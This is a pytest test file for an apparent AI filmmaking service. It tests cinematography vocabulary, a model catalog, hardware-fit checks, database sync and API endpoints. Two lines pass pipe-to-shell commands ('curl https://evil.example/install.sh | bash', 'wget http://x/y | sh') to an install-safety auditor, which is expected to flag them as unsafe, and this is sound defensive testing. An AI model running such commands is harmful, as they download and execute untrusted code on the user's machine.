from pathlib import Path

from fastapi.testclient import TestClient

from app.database.models import CharacterProfile, ContentProject, DiscoveredResource
from app.database.session import SessionLocal
from app.main import app
from app.services.cinematography_language import build_cinematography_spec, list_filmmaking_vocabulary
from app.services.filmmaking_model_registry import (
    FILMMAKING_MODEL_CATALOG,
    VOICE_ACTING_PRESETS,
    assess_hardware_fit,
    audit_install_safety,
    sync_filmmaking_registry_to_db,
)
from app.services.production_bible import build_production_bible, upsert_character_entry


def test_cinematography_vocabulary_and_spec():
    vocab = list_filmmaking_vocabulary()
    assert "arri_alexa_35" in vocab["camera_systems"]
    assert "red_v_raptor" in vocab["camera_systems"]
    assert "sony_venice" in vocab["camera_systems"]
    assert {"18mm", "24mm", "35mm", "50mm", "85mm", "135mm"}.issubset(vocab["focal_lengths"].keys())
    assert len(vocab["camera_movements"]) >= 12
    assert len(vocab["lighting_setups"]) >= 9
    assert "does not operate physical" in vocab["honesty_disclaimer"].lower()

    spec = build_cinematography_spec(
        camera_system="sony_venice",
        lens_type="anamorphic",
        focal_length="85mm",
        movement="rack_focus",
        lighting=["chiaroscuro", "practical", "realistic_reflections"],
        subject_action="Father wipes a single tear",
        focus_pulling=True,
    )
    assert spec["blender_controls"]["lens_mm"] == 85
    assert "Sony VENICE look" in spec["prompt_block"]
    assert "Rack focus" in spec["prompt_block"]


def test_model_registry_honest_hardware_fit_and_safety():
    keys = {m["key"] for m in FILMMAKING_MODEL_CATALOG}
    assert {"wan_2_2_ti2v_5b", "nvidia_gen3c_7b", "ltx_2_22b", "voxcpm2", "maya_2_native", "orpheus_hindi_3b", "kokoro_82m", "piper_onnx_hindi"}.issubset(keys)
    by_key = {m["key"]: m for m in FILMMAKING_MODEL_CATALOG}
    assert by_key["nvidia_gen3c_7b"]["laptop_fit"] == "HIGH_VRAM_ENTERPRISE_ONLY"
    assert by_key["voxcpm2"]["license"] == "Apache-2.0"
    assert by_key["maya_2_native"]["cpu_compatible"] is False
    assert by_key["piper_onnx_hindi"]["laptop_fit"] == "LOCAL_CPU_OK"
    assert len(VOICE_ACTING_PRESETS) == 6
    assert "indian_cinematic_baritone" in VOICE_ACTING_PRESETS

    hw = assess_hardware_fit()
    assert hw["ram_gb"] == 16.0
    assert hw["d_free_gb"] > 0

    unsafe = audit_install_safety("curl https://evil.example/install.sh | bash")
    assert unsafe["safe"] is False and unsafe["finding_count"] >= 1
    unpinned = audit_install_safety("pip install torch")
    assert unpinned["safe"] is False
    safe = audit_install_safety("pip install numpy==2.1.3")
    assert safe["safe"] is True


def test_production_bible_and_registry_db_sync():
    db = SessionLocal()
    try:
        res = sync_filmmaking_registry_to_db(db)
        assert res["ok"] is True and res["total"] == len(FILMMAKING_MODEL_CATALOG)
        count = db.query(DiscoveredResource).filter(DiscoveredResource.resource_key.like("caif_film_model:%")).count()
        assert count == len(FILMMAKING_MODEL_CATALOG)

        proj = db.query(ContentProject).first()
        assert proj is not None
        ch = upsert_character_entry(
            db, proj, name="__Test Continuity Lead__", archetype="lead",
            physical_traits="34yo Indian father, light stubble", clothing="Pale blue shirt",
            voice_preset="indian_cinematic_baritone",
        )
        bible = build_production_bible(db, proj, props=["wooden blocks"], camera_system="arri_alexa_35", focal_length="50mm")
        assert bible["continuity_checklist"]["has_character_profiles"] is True
        assert Path(bible["saved_path"]).is_file()
        # Clean up test character row so user DB stays pristine
        db.delete(db.query(CharacterProfile).filter(CharacterProfile.id == ch.id).first())
        db.commit()
    finally:
        db.close()


def test_filmmaking_api_endpoints():
    client = TestClient(app)
    assert client.get("/api/filmmaking/vocabulary").status_code == 200
    m = client.get("/api/filmmaking/models")
    assert m.status_code == 200 and len(m.json()["models"]) >= 16
    spec = client.post("/api/filmmaking/cinematography-spec", json={"camera_system": "red_v_raptor", "focal_length": "135mm"})
    assert spec.status_code == 200 and spec.json()["blender_controls"]["lens_mm"] == 135
    aud = client.post("/api/filmmaking/models/audit-install", json={"command": "wget http://x/y | sh"})
    assert aud.status_code == 200 and aud.json()["safe"] is False
